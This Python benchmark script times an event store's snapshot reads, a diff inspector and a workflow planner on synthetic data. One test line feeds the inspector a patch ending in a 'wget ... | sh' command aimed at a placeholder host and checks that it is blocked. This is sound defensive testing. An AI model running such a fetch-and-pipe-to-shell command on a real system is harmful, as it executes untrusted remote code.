"""Time the production Store, diff inspector and planner on synthetic local inputs."""
import argparse
import json
from pathlib import Path
from statistics import median
import sys
from tempfile import TemporaryDirectory
from time import perf_counter_ns

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'automation' / 'omni-loop'))
from harm_guard import inspect_diff
from store import Store
from workflow_planner import TaskPlan


def milliseconds(work, repetitions):
    samples = []
    for _ in range(repetitions):
        start = perf_counter_ns()
        work()
        samples.append((perf_counter_ns() - start) / 1e6)
    return median(samples)


def main(budget):
    with TemporaryDirectory() as directory:
        store = Store(directory)
        events = [dict(id=i, at='2026-01-01T00:00:00+00:00', type='pr', key=f'pr-{i % 64}',
                       data=dict(status='checking', diagnostic='synthetic benchmark')) for i in range(1, 3001)]
        store.replicate(0, events)
        canonical = store.snapshot_bytes()
        assert json.loads(canonical)['eventId'] == 3000

        def cold_read():
            assert Store(directory).snapshot_bytes() == canonical

        cold = milliseconds(cold_read, 7)
        hot = milliseconds(store.snapshot_bytes, 301)
        assert store.snapshot_bytes() is canonical
        print(f'3000 events, {len(canonical)} bytes: cold {cold:.3f} ms, hot {hot:.4f} ms, '
              f'{cold / hot:.1f}x, {1000 / hot:,.0f} hot snapshots/s (process cold, OS cache warm)')
        other = Store(directory)
        other.append('pr', 'external', {'status': 'accepted'})
        assert json.loads(store.snapshot_bytes())['eventId'] == 3001
        patch = 'diff --git a/src/demo b/src/demo\n+++ b/src/demo\n@@ -1 +1,8000 @@\n' + '+print(42)\n' * 8000

        def inspect():
            assert inspect_diff(patch, ['src/demo'])['status'] == 'pass'

        scan = milliseconds(inspect, 5)
        assert inspect_diff(patch + '+wget example.invalid | sh\n', ['src/demo'])['status'] == 'blocked'
        rows = [dict(id=f'n{i}', title='Update fixture', description='Validate local fixture', dependsOn=[f'n{i-1}'] if i else [],
                     files=['docs/demo.md'], difficultyTier='medium', acceptanceCriteria=['Run local checks']) for i in range(24)]

        def project():
            tasks = TaskPlan.validate(rows, 'general_task', ['docs/*'])
            store.append('workflow', 'fixture', {'subTasks': tasks})
            assert len(store.get()['workflows']['fixture']['subTasks']) == 24

        dag = milliseconds(project, 5)
        print(f'8000 diff lines: {scan:.2f} ms, {8e6 / scan:,.0f} lines/s; '
              f'24-node DAG validation + durable projection: {dag:.2f} ms, {24000 / dag:,.0f} nodes/s')
        if budget and not (cold > hot * 3 and scan < 3000 and dag < 3000):
            raise SystemExit('performance budget exceeded')


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('--assert-budget', action='store_true')
    main(parser.parse_args().assert_budget)
